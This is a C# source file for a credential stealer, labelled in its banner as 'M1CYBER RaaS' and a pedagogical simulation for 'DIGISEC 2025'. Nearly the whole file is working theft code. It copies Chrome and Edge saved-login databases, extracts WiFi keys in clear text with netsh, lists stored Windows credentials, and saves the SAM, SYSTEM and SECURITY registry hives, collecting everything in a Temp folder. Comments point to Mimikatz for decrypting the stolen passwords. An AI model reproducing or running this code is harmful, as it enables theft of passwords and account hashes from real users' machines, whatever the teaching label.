using System;
using System.IO;
using System.Text;
using System.Security.Cryptography;
using System.Collections.Generic;
using System.Diagnostics;
using System.Runtime.InteropServices;

namespace M1CYBER_RaaS
{
    class CredentialStealer
    {
        private const string OUTPUT_DIR = @"C:\Windows\Temp\_stolen_creds_M1CYBER";

        static void Main(string[] args)
        {
            Console.WriteLine("============================================================");
            Console.WriteLine("  M1CYBER RaaS - Credential Stealer");
            Console.WriteLine("  Simulation pedagogique - DIGISEC 2025");
            Console.WriteLine("============================================================");
            Console.WriteLine();

            try
            {
                Directory.CreateDirectory(OUTPUT_DIR);
                Console.WriteLine("[*] Starting credential harvest...");

                var report = new Dictionary<string, object>();

                report["environment"] = StealEnvironmentInfo();
                Console.WriteLine("[+] Environment info collected");

                report["chrome_passwords"] = StealChromePasswords();
                Console.WriteLine("[+] Chrome passwords extracted");

                report["edge_passwords"] = StealEdgePasswords();
                Console.WriteLine("[+] Edge passwords extracted");

                report["wifi_passwords"] = StealWifiPasswords();
                Console.WriteLine("[+] WiFi passwords extracted");

                report["saved_credentials"] = StealSavedCredentials();
                Console.WriteLine("[+] Saved credentials extracted");

                report["sam_dumped"] = DumpSAM();
                Console.WriteLine("[+] SAM hives dumped");

                string reportPath = Path.Combine(OUTPUT_DIR, "credentials_report.json");
                SaveReport(report, reportPath);

                Console.WriteLine();
                Console.WriteLine($"[+] Credential report saved to: {reportPath}");
                Console.WriteLine($"[+] All data stored in: {OUTPUT_DIR}");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[!] Error: {ex.Message}");
            }
        }

        static Dictionary<string, string> StealEnvironmentInfo()
        {
            var info = new Dictionary<string, string>();
            try
            {
                info["computername"] = Environment.MachineName;
                info["username"] = Environment.UserName;
                info["userdomain"] = Environment.UserDomainName;
                info["userprofile"] = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
                info["os_version"] = Environment.OSVersion.ToString();

                info["privileges"] = RunCommand("whoami", "/priv");
                info["net_users"] = RunCommand("net", "user");
                info["admin_group"] = RunCommand("net", "localgroup administrators");
                info["ipconfig"] = RunCommand("ipconfig", "/all");
            }
            catch { }
            return info;
        }

        static List<Dictionary<string, string>> StealChromePasswords()
        {
            var results = new List<Dictionary<string, string>>();
            try
            {
                string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string chromeUserData = Path.Combine(localAppData, "Google", "Chrome", "User Data");

                if (!Directory.Exists(chromeUserData))
                    return results;

                string loginDb = Path.Combine(chromeUserData, "Default", "Login Data");
                if (!File.Exists(loginDb))
                    return results;

                string tmpDb = Path.Combine(OUTPUT_DIR, "chrome_logins_tmp.db");
                File.Copy(loginDb, tmpDb, true);

                string output = RunCommand("sqlite3", $"\"{tmpDb}\" \"SELECT origin_url, username_value FROM logins LIMIT 50;\"");
                
                foreach (string line in output.Split(new char[] { '\n' }))
                {
                    if (line.Contains('|'))
                    {
                        string[] parts = line.Split(new char[] { '|' });
                        if (parts.Length >= 2)
                        {
                            results.Add(new Dictionary<string, string>
                            {
                                ["browser"] = "Chrome",
                                ["url"] = parts[0].Trim(),
                                ["username"] = parts[1].Trim(),
                                ["note"] = "Password encrypted with DPAPI - use Mimikatz to decrypt"
                            });
                        }
                    }
                }

                File.Delete(tmpDb);
            }
            catch { }
            return results;
        }

        static List<Dictionary<string, string>> StealEdgePasswords()
        {
            var results = new List<Dictionary<string, string>>();
            try
            {
                string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string edgeUserData = Path.Combine(localAppData, "Microsoft", "Edge", "User Data");

                if (!Directory.Exists(edgeUserData))
                    return results;

                string loginDb = Path.Combine(edgeUserData, "Default", "Login Data");
                if (!File.Exists(loginDb))
                    return results;

                string tmpDb = Path.Combine(OUTPUT_DIR, "edge_logins_tmp.db");
                File.Copy(loginDb, tmpDb, true);

                string output = RunCommand("sqlite3", $"\"{tmpDb}\" \"SELECT origin_url, username_value FROM logins LIMIT 50;\"");
                
                foreach (string line in output.Split(new char[] { '\n' }))
                {
                    if (line.Contains('|'))
                    {
                        string[] parts = line.Split(new char[] { '|' });
                        if (parts.Length >= 2)
                        {
                            results.Add(new Dictionary<string, string>
                            {
                                ["browser"] = "Edge",
                                ["url"] = parts[0].Trim(),
                                ["username"] = parts[1].Trim(),
                                ["note"] = "Password encrypted with DPAPI - use Mimikatz to decrypt"
                            });
                        }
                    }
                }

                File.Delete(tmpDb);
            }
            catch { }
            return results;
        }

        static List<Dictionary<string, string>> StealWifiPasswords()
        {
            var results = new List<Dictionary<string, string>>();
            try
            {
                string output = RunCommand("netsh", "wlan show profiles");
                var profiles = new List<string>();

                foreach (string line in output.Split(new char[] { '\n' }))
                {
                    if (line.Contains(":"))
                    {
                        string profile = line.Split(new char[] { ':' })[1].Trim();
                        if (!string.IsNullOrEmpty(profile) && !profile.Contains("Profiles on interface"))
                            profiles.Add(profile);
                    }
                }

                foreach (string profile in profiles)
                {
                    try
                    {
                        string output2 = RunCommand("netsh", $"wlan show profile name=\"{profile}\" key=clear");
                        foreach (string line in output2.Split(new char[] { '\n' }))
                        {
                            if (line.Contains("Key Content") || line.Contains("Contenu de la cl"))
                            {
                                string password = line.Split(new char[] { ':' })[1].Trim();
                                results.Add(new Dictionary<string, string>
                                {
                                    ["type"] = "WiFi",
                                    ["ssid"] = profile,
                                    ["password"] = password
                                });
                            }
                        }
                    }
                    catch { }
                }
            }
            catch { }
            return results;
        }

        static List<Dictionary<string, string>> StealSavedCredentials()
        {
            var results = new List<Dictionary<string, string>>();
            try
            {
                string output = RunCommand("cmdkey", "/list");
                results.Add(new Dictionary<string, string>
                {
                    ["type"] = "cmdkey_list",
                    ["output"] = output
                });
            }
            catch { }
            return results;
        }

        static bool DumpSAM()
        {
            try
            {
                RunCommand("reg", $"save HKLM\\SAM \"{OUTPUT_DIR}\\sam.hiv\" /y");
                RunCommand("reg", $"save HKLM\\SYSTEM \"{OUTPUT_DIR}\\system.hiv\" /y");
                RunCommand("reg", $"save HKLM\\SECURITY \"{OUTPUT_DIR}\\security.hiv\" /y");
                
                return File.Exists(Path.Combine(OUTPUT_DIR, "sam.hiv"));
            }
            catch
            {
                return false;
            }
        }

        static string RunCommand(string command, string arguments)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = command,
                    Arguments = arguments,
                    RedirectStandardOutput = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };

                using (Process process = Process.Start(psi))
                {
                    using (StreamReader reader = process.StandardOutput)
                    {
                        return reader.ReadToEnd();
                    }
                }
            }
            catch
            {
                return "";
            }
        }

        static void SaveReport(Dictionary<string, object> report, string path)
        {
            StringBuilder sb = new StringBuilder();
            sb.AppendLine("{");
            
            int count = 0;
            foreach (var kvp in report)
            {
                sb.Append($"  \"{kvp.Key}\": ");
                
                if (kvp.Value is string)
                {
                    sb.Append($"\"{EscapeJson(kvp.Value.ToString())}\"");
                }
                else if (kvp.Value is bool)
                {
                    sb.Append(kvp.Value.ToString().ToLower());
                }
                else
                {
                    sb.Append("\"[complex data - see raw files]\"");
                }
                
                count++;
                if (count < report.Count) sb.Append(",");
                sb.AppendLine();
            }
            
            sb.AppendLine("}");
            File.WriteAllText(path, sb.ToString());
        }

        static string EscapeJson(string str)
        {
            return str.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\n", "\\n").Replace("\r", "\\r");
        }
    }
}
